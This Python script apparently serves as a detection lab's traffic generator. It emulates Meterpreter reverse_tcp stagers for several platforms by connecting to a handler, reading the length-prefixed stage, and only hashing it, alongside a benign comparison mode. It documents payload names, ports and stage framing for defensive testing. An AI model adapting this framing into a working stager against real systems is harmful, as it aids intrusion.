#!/usr/bin/env python3
"""Stager emulator for the Meterpreter stage lab (lab host 'victim' only).
It does what a compromised host's reverse_tcp stager does on the wire - connect to the handler and read the stage -
and nothing else: the bytes are hashed and dropped, never executed. No session is ever established.
attack        : windows/meterpreter/reverse_tcp on 4444 (stager reads a 4-byte length, then the stage)
attack-x64    : windows/x64/meterpreter/reverse_tcp on 4447 (same framing, x64 metsrv)
attack-python : python/meterpreter/reverse_tcp on 4445 (stager reads a 4-byte big-endian length, then the stage)
attack-osx    : osx/x64/meterpreter/reverse_tcp on 4446 (reads whatever the handler sends until it goes quiet)
benign        : the same reads against the benign file service, plus an HTTP download of a benign PE
"""
import hashlib, os, socket, struct, sys, time, urllib.request

MODE = os.environ.get("MODE", "attack")
HOST = "victim"

def connect(port, wait=1200):
    end = time.time() + wait
    while time.time() < end:
        try:
            return socket.create_connection((HOST, port), timeout=10)
        except OSError:
            time.sleep(2)
    sys.exit("handler on %d never came up" % port)

def read_exact(s, n):
    buf = b""
    while len(buf) < n:
        c = s.recv(min(65536, n - len(buf)))
        if not c:
            break
        buf += c
    return buf

def read_idle(s, idle=5.0):
    s.settimeout(idle); buf = b""
    try:
        while True:
            c = s.recv(65536)
            if not c:
                break
            buf += c
    except socket.timeout:
        pass
    return buf

def staged(port, fmt):
    s = connect(port)
    hdr = read_exact(s, 4)
    n = struct.unpack(fmt, hdr)[0]
    body = read_exact(s, n)
    print("port %d: length %d, got %d, head %r, sha256 %s" % (port, n, len(body), body[:16], hashlib.sha256(body).hexdigest()))
    s.close()

time.sleep(3)
if MODE == "attack":
    staged(4444, "<I")
elif MODE == "attack-x64":
    staged(4447, "<I")
elif MODE == "attack-python":
    staged(4445, ">I")
elif MODE == "attack-osx":
    s = connect(4446); b = read_idle(s)
    print("port 4446: got %d bytes, head %r, sha256 %s" % (len(b), b[:16], hashlib.sha256(b).hexdigest())); s.close()
elif MODE == "benign":
    for i in range(3):
        staged(4444, "<I"); time.sleep(1)
    for i in range(3):
        staged(4445, ">I"); time.sleep(1)
    for i in range(60):
        try:
            d = urllib.request.urlopen("http://victim:8080/w32.exe", timeout=10).read(); break
        except OSError:
            time.sleep(1)
    print("http w32.exe", len(d), d[:2])
else:
    sys.exit("unknown mode " + MODE)
print("done", MODE)
